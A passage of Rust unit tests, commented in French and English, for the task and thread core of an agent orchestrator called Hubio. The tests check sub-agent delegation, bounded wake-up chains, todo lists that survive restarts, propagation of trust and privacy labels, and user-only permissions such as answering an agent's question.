        let sorter = Peer::Agent("org.hubio.file-sorter".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Ouvre YouTube", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let refused = |core: &mut Core, peer: &Peer, v: Value| {
            !core.handle_as(peer, serde_json::from_value(v).unwrap()).ok
        };
        let fail = json!({"method": "fail_task", "params": {"task": task, "reason": "Le modèle ne répond pas : délai dépassé"}});
        // Seul l'agent de la tâche peut y renoncer.
        assert!(refused(&mut core, &sorter, fail.clone()));
        assert!(refused(&mut core, &Peer::User, fail.clone()));
        let t = run(&mut core, &hubio, fail.clone());
        assert_eq!(t["state"], "failed");
        // Elle n'est plus en cours : l'agent passe à la suivante.
        assert_eq!(core.tasks[&task].state, crate::core::TaskState::Failed);
        assert!(refused(&mut core, &hubio, fail));
        let events = core.events.get(&task).unwrap();
        let last = events.last().unwrap();
        assert_eq!(last.kind, "task_failed");
        assert_eq!(
            last.body["reason"],
            "Le modèle ne répond pas : délai dépassé"
        );
    }

    /// Décision 30 : un thread est un sous-agent de Hubio, avec les limites
    /// d'une réponse (Settings › Limits), au plus `threads_at_once` à la
    /// fois ; à sa limite, il fait une pause et l'utilisateur le laisse
    /// continuer.
    #[test]
    fn threads_are_sub_agents_with_reply_limits() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        core.limits.threads_at_once = 2;
        // Une demande sans budget a celui d'une réponse.
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range tout", "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        assert_eq!(
            core.task(parent).unwrap().limits,
            core.limits.reply_budget()
        );
        let delegate = |core: &mut Core, op: &str| {
            let r = core.handle_as(
                &hubio,
                serde_json::from_value(json!({"method": "call_tool", "params": {"task": parent, "op": op, "name": DELEGATE_TOOL, "arguments": {"agent": "org.hubio.file-sorter", "description": format!("Ranger {op}")}, "reason": "x"}})).unwrap(),
            );
            r.result.unwrap()
        };
        let a = delegate(&mut core, "a");
        assert_eq!(a["output"]["is_error"], false, "{a}");
        assert_eq!(delegate(&mut core, "b")["output"]["is_error"], false);
        let third = delegate(&mut core, "c");
        assert_eq!(third["output"]["is_error"], true, "{third}");
        assert!(
            third.to_string().contains("2 threads are already working"),
            "{third}"
        );
        let first: Value = serde_json::from_str(a["output"]["content"].as_str().unwrap()).unwrap();
        let first = first["thread"].as_u64().unwrap();

        // Les threads, tels que l'interface les lit.
        let threads = run(&mut core, &Peer::User, json!({"method": "list_threads"}));
        let threads = threads.as_array().unwrap();
        assert_eq!(threads.len(), 2);
        assert_eq!(threads[1]["id"], first);
        assert_eq!(threads[1]["status"], "working");
        assert_eq!(threads[1]["turns"], json!([first]));

        // Ce qu'il a fait : son activité, pas celle de Hubio.
        let activity = run(
            &mut core,
            &Peer::User,
            json!({"method": "thread_activity", "params": {"thread": first}}),
        );
        let text = activity.to_string();
        assert!(
            text.contains("Ranger a") && !text.contains("Ranger b"),
            "{text}"
        );
        let hubio_activity = run(
            &mut core,
            &Peer::User,
            json!({"method": "thread_activity", "params": {}}),
        );
        assert!(hubio_activity.to_string().contains("Range tout"));

        // À sa limite, il fait une pause ; « Continue » lui donne une
        // réponse de plus.
        core.limit_reached(first, crate::budget::Dimension::Turns)
            .unwrap();
        let threads = run(&mut core, &Peer::User, json!({"method": "list_threads"}));
        assert_eq!(threads[1]["status"], "paused");
        let before = core.task(first).unwrap().limits.turns;
        run(
            &mut core,
            &Peer::User,
            json!({"method": "continue_task", "params": {"task": first}}),
        );
        let t = core.task(first).unwrap();
        assert_eq!(t.limits.turns, before + 30);
        assert!(t.exhausted.is_none());
        // Pas deux fois : il n'est plus à sa limite.
        let again = core.handle_as(
            &Peer::User,
            serde_json::from_value(json!({"method": "continue_task", "params": {"task": first}}))
                .unwrap(),
        );
        assert!(!again.ok);
    }

    #[test]
    fn a_thread_has_a_short_title_an_outcome_and_a_seen_mark() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let sorter = Peer::Agent("org.hubio.file-sorter".parse().unwrap());
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range mes téléchargements", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let delegate = |core: &mut Core, op: &str, args: Value| {
            let r = run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": parent, "op": op, "name": DELEGATE_TOOL, "arguments": args, "reason": "x"}}),
            );
            assert_eq!(r["status"], "done", "{r}");
            let out: Value =
                serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
            out["thread"].as_u64().unwrap()
        };
        // The orchestrator's title, on one line.
        let titled = delegate(
            &mut core,
            "a",
            json!({"agent": "org.hubio.file-sorter", "description": "Range les PDF de ~/Downloads dans ~/Documents/PDF, puis dis-moi combien.", "title": "  Ranger les\n PDF  "}),
        );
        assert_eq!(core.task(titled).unwrap().title, "Ranger les PDF");
        // None given: cut from the request.
        let cut = delegate(
            &mut core,
            "b",
            json!({"agent": "org.hubio.file-sorter", "description": "Chercher des Airbnb ou grands logements pour 34 personnes à Valence (Espagne) et résumer les options"}),
        );
        assert_eq!(
            core.task(cut).unwrap().title,
            "Chercher des Airbnb ou grands logements…"
        );
        assert!(core.task(cut).unwrap().description.contains("34 personnes"));

        // The outcome: the first line of the summary, without Markdown.
        run(
            &mut core,
            &sorter,
            json!({"method": "complete_task", "params": {"task": titled, "summary": "## Fait\n\n**12 PDF** rangés dans ~/Documents/PDF.\n- a.pdf"}}),
        );
        assert_eq!(
            core.task(titled).unwrap().outcome.as_deref(),
            Some("12 PDF rangés dans ~/Documents/PDF.")
        );

        // Seen: one event, then none while nothing changes; the age stays.
        let age = core.task(titled).unwrap().last_ts_ms();
        let seen = |core: &mut Core| {
            run(
                core,
                &Peer::User,
                json!({"method": "mark_thread_seen", "params": {"thread": titled}}),
            )["seen"]
                .as_u64()
        };
        let first = seen(&mut core).expect("marked seen");
        assert_eq!(seen(&mut core), Some(first));
        let t = core.task(titled).unwrap();
        assert!(t.last < first, "seeing is not activity");
        assert_eq!(t.last_ts_ms(), age);
        // An agent can't mark a thread as seen.
        let r = core.handle_as(
            &sorter,
            serde_json::from_value(
                json!({"method": "mark_thread_seen", "params": {"thread": titled}}),
            )
            .unwrap(),
        );
        assert!(!r.ok);
    }

    #[test]
    fn a_finished_thread_wakes_the_orchestrator() {
        use crate::core::{MAX_WAKE_DEPTH, WAKE_STEPS};
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let sorter = Peer::Agent("org.hubio.file-sorter".parse().unwrap());
        let ask = |core: &mut Core| {
            run(
                core,
                &Peer::User,
                json!({"method": "create_task", "params": {"description": "Range mes téléchargements", "budget": 10, "agent": "org.hubio.assistant"}}),
            )["id"]
                .as_u64()
                .unwrap()
        };
        let delegate = |core: &mut Core, parent: u64| {
            let r = run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": parent, "op": "d", "name": DELEGATE_TOOL, "arguments": {"agent": "org.hubio.file-sorter", "description": "Ranger"}, "reason": "x"}}),
            );
            assert_eq!(r["status"], "done", "{r}");
            let out: Value =
                serde_json::from_str(r["output"]["content"].as_str().unwrap()).unwrap();
            out["thread"].as_u64().unwrap()
        };
        let complete = |core: &mut Core, peer: &Peer, task: u64| {
            run(
                core,
                peer,
                json!({"method": "complete_task", "params": {"task": task, "summary": "Trois fichiers rangés."}}),
            );
        };
        let wakes = |core: &Core| -> Vec<u64> {
            core.tasks
                .values()
                .filter(|t| t.wake.is_some())
                .map(|t| t.id)
                .collect()
        };

        let parent = ask(&mut core);
        let thread = delegate(&mut core, parent);
        core.emit(thread, "labels_added", json!({"add": {"untrusted": true}}))
            .unwrap();
        assert!(wakes(&core).is_empty());
        complete(&mut core, &sorter, thread);
        let woken = wakes(&core);
        assert_eq!(woken.len(), 1);
        let w = core.task(woken[0]).unwrap().clone();
        assert_eq!(w.agent.as_ref().unwrap().as_str(), "org.hubio.assistant");
        assert_eq!(w.parent, None);
        assert_eq!(w.wake.as_ref().unwrap().threads, vec![thread]);
        assert_eq!(w.limits.turns, WAKE_STEPS);
        assert_eq!(w.limits.actions, core.limits.reply_budget().actions);
        assert!(w.labels.untrusted, "les étiquettes du thread suivent");
        assert!(w.description.contains("Trois fichiers rangés."));

        // Se taire : réservé à une tâche de réveil.
        let skip = |core: &mut Core, task: u64| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": "s", "name": SKIP_TOOL, "arguments": {}, "reason": "x"}}),
            )
        };
        assert_eq!(skip(&mut core, parent)["status"], "invalid");
        assert_eq!(skip(&mut core, w.id)["status"], "done");
        assert!(core.task(w.id).unwrap().silent);

        // La réponse de l'orchestrateur à un réveil ne réveille personne
        // (ce n'est pas un thread), et un thread arrêté par l'utilisateur
        // non plus.
        complete(&mut core, &hubio, w.id);
        assert_eq!(wakes(&core).len(), 1);
        let parent2 = ask(&mut core);
        let stopped = delegate(&mut core, parent2);
        run(
            &mut core,
            &Peer::User,
            json!({"method": "cancel_task", "params": {"task": stopped}}),
        );
        assert_eq!(wakes(&core).len(), 1);

        // La chaîne est bornée : un thread lancé au dernier niveau de
        // réveil ne réveille plus.
        let mut level = ask(&mut core);
        for depth in 1..=MAX_WAKE_DEPTH + 1 {
            let before = wakes(&core).len();
            let t = delegate(&mut core, level);
            complete(&mut core, &sorter, t);
            let after = wakes(&core);
            if depth <= MAX_WAKE_DEPTH {
                assert_eq!(after.len(), before + 1, "niveau {depth}");
                level = *after.last().unwrap();
                assert_eq!(
                    core.task(level).unwrap().wake.as_ref().unwrap().depth,
                    depth
                );
            } else {
                assert_eq!(after.len(), before, "pas de réveil au-delà");
            }
        }
    }

    /// L'utilisateur écrit dans un thread : une suite, confiée au même
    /// agent, qui relit le thread. Un message hors sujet est renvoyé à
    /// Hubio, qui le confie à un autre thread ; le cœur note où il est allé.
    #[test]
    fn hubio_and_a_thread_cannot_wake_each_other_forever() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let sorter = sorter();
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, task: u64, op: &str, name: &str, args: Value| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "x"}}),
            )
        };
        let r = call(
            &mut core,
            parent,
            "1",
            DELEGATE_TOOL,
            json!({"agent": "org.hubio.file-sorter", "description": "Range mes téléchargements"}),
        );
        let thread = serde_json::from_str::<Value>(r["output"]["content"].as_str().unwrap())
            .unwrap()["thread"]
            .as_u64()
            .unwrap();
        let last_wake = |core: &Core| {
            core.tasks
                .values()
                .filter(|t| t.wake.is_some())
                .map(|t| t.id)
                .max()
        };
        // Chaque tour : le thread finit, Hubio est réveillé et lui réécrit.
        let mut turn = thread;
        let mut wakes = 0;
        for round in 0..5 {
            let before = last_wake(&core);
            run(
                &mut core,
                &sorter,
                json!({"method": "complete_task", "params": {"task": turn, "summary": "Fait."}}),
            );
            let Some(w) = last_wake(&core).filter(|w| Some(*w) != before) else {
                break;
            };
            wakes += 1;
            let r = call(
                &mut core,
                w,
                &format!("f{round}"),
                FORWARD_TOOL,
                json!({"thread": thread, "message": "Encore"}),
            );
            assert_eq!(r["status"], "done", "{r}");
            turn = serde_json::from_str::<Value>(r["output"]["content"].as_str().unwrap()).unwrap()
                ["message"]
                .as_u64()
                .unwrap();
        }
        assert_eq!(wakes, crate::core::MAX_WAKE_DEPTH as usize);

        // Un thread arrêté par l'utilisateur, Hubio ne le relance pas.
        let w = last_wake(&core).unwrap();
        let other = call(
            &mut core,
            parent,
            "2",
            DELEGATE_TOOL,
            json!({"agent": "org.hubio.file-sorter", "description": "Range le bureau"}),
        );
        let other = serde_json::from_str::<Value>(other["output"]["content"].as_str().unwrap())
            .unwrap()["thread"]
            .as_u64()
            .unwrap();
        run(
            &mut core,
            &Peer::User,
            json!({"method": "cancel_task", "params": {"task": other}}),
        );
        let r = call(
            &mut core,
            w,
            "x",
            FORWARD_TOOL,
            json!({"thread": other, "message": "Reprends"}),
        );
        assert_eq!(r["output"]["is_error"], true, "{r}");
        // L'utilisateur, si.
        let r = core.handle_as(&Peer::User, serde_json::from_value(json!({"method": "write_to_thread", "params": {"thread": other, "text": "Reprends"}})).unwrap());
        assert!(r.ok, "{:?}", r.error);
    }

    #[test]
    fn a_thread_passes_an_off_topic_message_to_hubio() {
        use crate::core::Writer;
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let sorter = sorter();
        let notes = Peer::Agent("org.hubio.folder-summarizer".parse().unwrap());
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range et note", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let hubio_call = |core: &mut Core, task: u64, op: &str, name: &str, args: Value| {
            let r = run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "x"}}),
            );
            assert_eq!(r["status"], "done", "{r}");
            serde_json::from_str::<Value>(r["output"]["content"].as_str().unwrap())
                .unwrap_or(Value::Null)
        };
        let tidy = hubio_call(
            &mut core,
            parent,
            "1",
            DELEGATE_TOOL,
            json!({"agent": "org.hubio.file-sorter", "description": "Range mes téléchargements"}),
        )["thread"]
            .as_u64()
            .unwrap();
        let note = hubio_call(&mut core, parent, "2", DELEGATE_TOOL, json!({"agent": "org.hubio.folder-summarizer", "description": "Note les idées pour l'accueil"}))["thread"].as_u64().unwrap();
        run(
            &mut core,
            &sorter,
            json!({"method": "complete_task", "params": {"task": tidy, "summary": "Trois fichiers rangés."}}),
        );
        let wakes_before = core.tasks.values().filter(|t| t.wake.is_some()).count();

        // Seul un thread reçoit un message ; un message vide est refusé.
        let write = |core: &mut Core, thread: u64, text: &str| {
            core.handle_as(&Peer::User, serde_json::from_value(json!({"method": "write_to_thread", "params": {"thread": thread, "text": text}})).unwrap())
        };
        assert!(!write(&mut core, parent, "salut").ok);
        assert!(!write(&mut core, tidy, "  ").ok);
        let r = write(
            &mut core,
            tidy,
            "Et mets l'horloge en haut à droite de l'accueil",
        );
        assert!(r.ok, "{:?}", r.error);
        let followup = r.result.unwrap()["id"].as_u64().unwrap();
        let t = core.task(followup).unwrap().clone();
        assert_eq!(t.follows, Some(tidy));
        assert_eq!(t.parent, Some(parent));
        assert_eq!(t.written_by, Some(Writer::User));
        assert_eq!(t.agent.as_ref().unwrap().as_str(), "org.hubio.file-sorter");

        // L'agent relit le thread : la demande de départ et sa réponse.
        let history = run(
            &mut core,
            &sorter,
            json!({"method": "hub_history", "params": {"task": followup}}),
        );
        assert_eq!(history["thread"], tidy);
        assert_eq!(history["written_by"], "user");
        assert_eq!(
            history["exchanges"][0]["request"],
            "Range mes téléchargements"
        );
        assert_eq!(history["exchanges"][0]["reply"], "Trois fichiers rangés.");

        // Il peut le renvoyer (outil ajouté à cette tâche seulement).
        let tools = run(
            &mut core,
            &sorter,
            json!({"method": "list_tools", "params": {"task": followup}}),
        );
        assert!(tools.to_string().contains(REDIRECT_TOOL));
        let tools = run(
            &mut core,
            &notes,
            json!({"method": "list_tools", "params": {"task": note}}),
        );
        assert!(!tools.to_string().contains(REDIRECT_TOOL));
        let redirect = |core: &mut Core, op: &str| {
            run(
                core,
                &sorter,
                json!({"method": "call_tool", "params": {"task": followup, "op": op, "name": REDIRECT_TOOL, "arguments": {"note": "Ça concerne l'accueil, pas ce rangement."}, "reason": "x"}}),
            )
        };
        assert_eq!(redirect(&mut core, "r")["status"], "done");
        assert_eq!(redirect(&mut core, "r2")["status"], "done");
        assert_eq!(
            core.task(followup).unwrap().redirected.as_deref(),
            Some("Ça concerne l'accueil, pas ce rangement.")
        );
        // Après le renvoi, l'agent ne fait plus rien de ce message.
        let moved = call_tool(&mut core, followup, "m", "fs_move", move_a());
        assert_eq!(moved["status"], "invalid", "{moved}");

        // Un seul réveil, sans étiquettes, avec le message mot pour mot et
        // les threads de Hubio.
        let woken: Vec<_> = core
            .tasks
            .values()
            .filter(|t| {
                t.wake
                    .as_ref()
                    .is_some_and(|w| w.reason == hubio_protocol::model::WakeReason::Redirected)
            })
            .cloned()
            .collect();
        assert_eq!(woken.len(), 1);
        let w = &woken[0];
        assert_eq!(w.wake.as_ref().unwrap().threads, vec![followup]);
        assert!(
            w.description
                .contains("Et mets l'horloge en haut à droite de l'accueil")
        );
        assert!(
            w.description
                .contains(&format!("thread {note} “Note les idées pour l'accueil”"))
        );
        assert!(
            !w.description.contains("Ça concerne"),
            "rien de l'agent du thread"
        );
        assert_eq!(w.labels, Labels::default());

        // Conclure la suite renvoyée ne réveille pas une deuxième fois.
        run(
            &mut core,
            &sorter,
            json!({"method": "complete_task", "params": {"task": followup, "summary": "Ça concerne l'accueil, pas ce rangement."}}),
        );
        assert_eq!(
            core.tasks.values().filter(|t| t.wake.is_some()).count(),
            wakes_before + 1
        );

        // Hubio voit ses threads, et confie le message au bon.
        let listed = hubio_call(&mut core, w.id, "l", THREADS_TOOL, json!({}));
        let listed = listed.as_array().unwrap();
        assert_eq!(listed.len(), 2, "les suites ne sont pas des threads");
        assert_eq!(listed[0]["thread"], note);
        // Pas au thread d'où il vient.
        let back = run(
            &mut core,
            &hubio,
            json!({"method": "call_tool", "params": {"task": w.id, "op": "b", "name": FORWARD_TOOL, "arguments": {"thread": tidy, "message": "x"}, "reason": "x"}}),
        );
        assert_eq!(back["output"]["is_error"], true, "{back}");
        let fwd = hubio_call(
            &mut core,
            w.id,
            "f",
            FORWARD_TOOL,
            json!({"thread": note, "message": "Et mets l'horloge en haut à droite de l'accueil"}),
        );
        assert_eq!(fwd["thread"], note);
        let second = fwd["message"].as_u64().unwrap();
        let s2 = core.task(second).unwrap();
        assert_eq!(s2.follows, Some(note));
        assert_eq!(s2.written_by, Some(Writer::Orchestrator));
        assert_eq!(s2.forwarded_from, Some(followup));
        assert_eq!(core.task(followup).unwrap().routed_to, Some(note));
        // Un message de Hubio ne se renvoie pas.
        let tools = run(
            &mut core,
            &notes,
            json!({"method": "list_tools", "params": {"task": second}}),
        );
        assert!(!tools.to_string().contains(REDIRECT_TOOL));

        // Quand cette suite finit, Hubio est réveillé (il prévient
        // l'utilisateur) ; une suite écrite par l'utilisateur, non.
        let before = core.tasks.values().filter(|t| t.wake.is_some()).count();
        run(
            &mut core,
            &notes,
            json!({"method": "complete_task", "params": {"task": note, "summary": "Noté."}}),
        );
        run(
            &mut core,
            &notes,
            json!({"method": "complete_task", "params": {"task": second, "summary": "Noté aussi."}}),
        );
        assert_eq!(
            core.tasks.values().filter(|t| t.wake.is_some()).count(),
            before + 2
        );
        let mine = write(&mut core, note, "Merci, ajoute la météo")
            .result
            .unwrap()["id"]
            .as_u64()
            .unwrap();
        run(
            &mut core,
            &notes,
            json!({"method": "complete_task", "params": {"task": mine, "summary": "Ajouté."}}),
        );
        assert_eq!(
            core.tasks.values().filter(|t| t.wake.is_some()).count(),
            before + 2
        );

        // Au rejeu des journaux, tout est retrouvé.
        drop(core);
        let core = open(&f);
        assert_eq!(core.task(followup).unwrap().routed_to, Some(note));
        assert!(core.task(followup).unwrap().redirected.is_some());
        assert_eq!(core.task(second).unwrap().forwarded_from, Some(followup));
        assert_eq!(core.task(mine).unwrap().follows, Some(note));
    }

    /// Un agent publie sa liste de tâches : gardée sur la tâche et dans le
    /// fil, sans demande, sans action au budget, et refusée si mal formée.
    #[test]
    fn an_agent_publishes_its_todo_list() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Prépare mon voyage", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let call = |core: &mut Core, op: &str, args: Value| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": TODO_TOOL, "arguments": args, "reason": "dire où j'en suis"}}),
            )
        };
        let todo_items = json!({"items": [
            {"title": "Lister", "status": "done"},
            {"title": "Ranger", "status": "in_progress"},
            {"title": "Conclure", "status": "pending"}
        ]});
        let done = call(&mut core, "1", todo_items.clone());
        assert_eq!(done["status"], "done", "{done}");
        let t = core.task(task).unwrap();
        assert_eq!(t.todo.len(), 3);
        assert_eq!(t.todo[1].title, "Ranger");
        assert_eq!(t.used, 0, "la liste ne coûte pas d'action");
        assert!(core.requests.is_empty(), "aucune demande");

        // La même liste ne réécrit rien ; une liste mal formée est refusée.
        let last = core.task(task).unwrap().last;
        call(&mut core, "2", todo_items);
        assert_eq!(core.task(task).unwrap().last, last);
        let two_active = json!({"items": [
            {"title": "a", "status": "in_progress"},
            {"title": "b", "status": "in_progress"}
        ]});
        assert_eq!(call(&mut core, "3", two_active)["status"], "invalid");

        // Le fil la porte dans l'état de la tâche.
        let stream = run(
            &mut core,
            &Peer::User,
            json!({"method": "task_stream", "params": {"task": task, "after": 0, "limit": 200, "timeout_ms": 0}}),
        );
        let stream = stream["events"].to_string();
        assert!(
            stream.contains("/todo") && stream.contains("Conclure"),
            "{stream}"
        );
        // Le texte est dans un bloc, pas dans le corps de l'événement.
        let raw = serde_json::to_string(core.events.get(&task).unwrap()).unwrap();
        assert!(!raw.contains("Conclure"));
    }

    /// Several lists at once: a reply starts another without touching the
    /// first, and the next request picks up the one left unfinished.
    #[test]
    fn a_later_reply_picks_up_an_unfinished_list() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let ask = |core: &mut Core, text: &str| {
            run(
                core,
                &Peer::User,
                json!({"method": "create_task", "params": {"description": text, "budget": 10, "agent": "org.hubio.assistant"}}),
            )["id"]
                .as_u64()
                .unwrap()
        };
        let write = |core: &mut Core, task: u64, op: &str, args: Value| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": op, "name": TODO_TOOL, "arguments": args, "reason": "plan"}}),
            )
        };
        let finish = |core: &mut Core, task: u64| {
            run(
                core,
                &hubio,
                json!({"method": "complete_task", "params": {"task": task, "summary": "ok"}}),
            )
        };
        let history = |core: &mut Core, task: u64| {
            run(
                core,
                &hubio,
                json!({"method": "hub_history", "params": {"task": task}}),
            )["lists"]
                .clone()
        };
        let items = |a: &str, b: &str| json!([{"title": "Book the train", "status": a}, {"title": "Book the hotel", "status": b}]);

        let first = ask(&mut core, "Plan my trip");
        let trip = first.to_string();
        write(
            &mut core,
            first,
            "1",
            json!({"title": "Trip", "items": items("done", "in_progress")}),
        );
        let second_list = write(
            &mut core,
            first,
            "2",
            json!({"new": true, "title": "Taxes", "items": [{"title": "Find the form", "status": "done"}]}),
        );
        let content = second_list["output"]["content"].as_str().unwrap();
        assert!(
            content.contains(&format!("\"list\":\"{first}.2\"")) && content.contains("Trip"),
            "{content}"
        );
        // The same call after a restart finds its list, it starts no other.
        write(
            &mut core,
            first,
            "2",
            json!({"new": true, "title": "Taxes", "items": [{"title": "Find the form", "status": "done"}]}),
        );
        assert_eq!(core.task(first).unwrap().todo_lists.len(), 2);

        // While that reply works, another one can't take its list.
        let second = ask(&mut core, "Go on with the trip");
        assert_eq!(history(&mut core, second), json!([]));
        let taken = json!({"list": trip, "items": items("done", "done")});
        assert_eq!(
            write(&mut core, second, "1", taken.clone())["status"],
            "invalid"
        );
        finish(&mut core, first);

        // Only the unfinished one comes back, and it keeps its title.
        let open_lists = history(&mut core, second);
        assert_eq!(open_lists.as_array().unwrap().len(), 1, "{open_lists}");
        assert_eq!(open_lists[0]["id"], json!(trip));
        assert_eq!(write(&mut core, second, "2", taken)["status"], "done");
        let resumed = &core.task(second).unwrap().todo_lists[0];
        assert_eq!(resumed.id, trip);
        assert_eq!(resumed.title.as_deref(), Some("Trip"));
        assert!(!resumed.is_open());
        // What the first reply did stays as it left it.
        assert!(core.task(first).unwrap().todo_lists[0].is_open());
        // A list of its own does not take the number of the one it picked up.
        write(
            &mut core,
            second,
            "3",
            json!({"new": true, "items": items("in_progress", "pending")}),
        );
        assert_eq!(
            core.task(second).unwrap().todo_lists[1].id,
            second.to_string()
        );
        assert_eq!(
            write(&mut core, second, "4", json!({"list": "999", "items": []}))["status"],
            "invalid"
        );
        // Refused while the list was taken: the same call stays refused.
        let refused = json!({"list": trip, "items": items("pending", "pending")});
        assert_eq!(write(&mut core, second, "1", refused)["status"], "invalid");
        finish(&mut core, second);

        // It all survives a restart.
        let before = core.task(second).unwrap().todo_lists.clone();
        drop(core);
        let mut core = open(&f);
        assert_eq!(core.task(second).unwrap().todo_lists, before);

        // What an untrusted reply wrote does not come back to the next one.
        core.emit(
            second,
            "labels_added",
            json!({"add": {"untrusted": true}, "from": "test"}),
        )
        .unwrap();
        let third = ask(&mut core, "And now?");
        assert_eq!(history(&mut core, third), json!([]));
        let mine = json!({"list": second.to_string(), "items": items("done", "done")});
        assert_eq!(write(&mut core, third, "1", mine)["status"], "invalid");
        finish(&mut core, third);

        // A private list labels the reply that hears about it, but not every
        // later reply for good.
        let private = ask(&mut core, "Something private");
        write(
            &mut core,
            private,
            "1",
            json!({"items": items("done", "pending")}),
        );
        core.emit(
            private,
            "labels_added",
            json!({"add": {"private": true}, "from": "test"}),
        )
        .unwrap();
        finish(&mut core, private);
        let next = ask(&mut core, "Next");
        assert_eq!(history(&mut core, next).as_array().unwrap().len(), 1);
        assert!(core.task(next).unwrap().labels.private);
        finish(&mut core, next);
        // Cleared of that chain: only the list itself could label them.
        core.tasks.get_mut(&next).unwrap().labels = Labels::default();
        for _ in 0..6 {
            let t = ask(&mut core, "Hello");
            finish(&mut core, t);
        }
        let late = ask(&mut core, "Much later");
        assert_eq!(history(&mut core, late), json!([]));
        assert!(!core.task(late).unwrap().labels.private);
    }

    /// In a thread, the next message continues the thread's lists.
    #[test]
    fn a_thread_goes_on_with_its_list() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let parent = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Tidy", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let started = run(
            &mut core,
            &hubio,
            json!({"method": "call_tool", "params": {"task": parent, "op": "1", "name": "task_delegate",
                "arguments": {"agent": "org.hubio.file-sorter", "description": "Tidy the downloads"}, "reason": "tidy"}}),
        );
        let thread = core
            .tasks
            .values()
            .find(|t| t.parent == Some(parent))
            .unwrap_or_else(|| panic!("no thread: {started}"))
            .id;
        let sorter = Peer::Agent("org.hubio.file-sorter".parse().unwrap());
        run(
            &mut core,
            &sorter,
            json!({"method": "call_tool", "params": {"task": thread, "op": "1", "name": TODO_TOOL,
                "arguments": {"items": [{"title": "Look", "status": "in_progress"}]}, "reason": "plan"}}),
        );
        run(
            &mut core,
            &sorter,
            json!({"method": "complete_task", "params": {"task": thread, "summary": "ok"}}),
        );
        let next = run(
            &mut core,
            &Peer::User,
            json!({"method": "write_to_thread", "params": {"thread": thread, "text": "Go on"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let history = run(
            &mut core,
            &sorter,
            json!({"method": "hub_history", "params": {"task": next}}),
        );
        assert_eq!(
            history["lists"][0]["id"],
            json!(thread.to_string()),
            "{history}"
        );
    }

    /// Un agent pose une question : la tâche attend, l'utilisateur choisit,
    /// le même appel rend alors le choix. Rien ne passe par la politique.
    #[test]
    fn an_agent_asks_the_user_a_question() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Range mes photos", "budget": 10, "agent": "org.hubio.assistant"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let ask = json!({
            "question": "Comment ranger les photos ?",
            "options": [
                {"label": "Par année", "detail": "Un dossier par année."},
                {"label": "Par lieu"}
            ],
            "recommended": 0
        });
        let call = |core: &mut Core| {
            run(
                core,
                &hubio,
                json!({"method": "call_tool", "params": {"task": task, "op": "q1", "name": ASK_TOOL, "arguments": ask, "reason": "choix de l'utilisateur"}}),
            )
        };
        let pending = call(&mut core);
        assert_eq!(pending["status"], "pending", "{pending}");
        let request = pending["request"].as_u64().unwrap();
        let t = core.task(task).unwrap();
        assert_eq!(t.state, crate::core::TaskState::Suspended);
        assert_eq!(t.questions.len(), 1);
        assert_eq!(t.used, 0, "la question ne coûte pas d'action");
        // Rappelé avant la réponse : toujours en attente, pas de doublon.
        assert_eq!(call(&mut core)["status"], "pending");
        assert_eq!(core.task(task).unwrap().questions.len(), 1);

        // Un agent ne répond pas à la place de l'utilisateur ; un choix hors liste est refusé.
        let answer = |choice: u32| json!({"method": "answer_question", "params": {"request": request, "choice": choice}});
        let refused = core.handle_as(&hubio, serde_json::from_value(answer(1)).unwrap());
        assert!(!refused.ok);
        let refused = core.handle_as(&Peer::User, serde_json::from_value(answer(7)).unwrap());
        assert!(!refused.ok);

        run(&mut core, &Peer::User, answer(1));
        let t = core.task(task).unwrap();
        assert_eq!(t.state, crate::core::TaskState::Running);
        assert_eq!(t.questions[0].choice, Some(1));
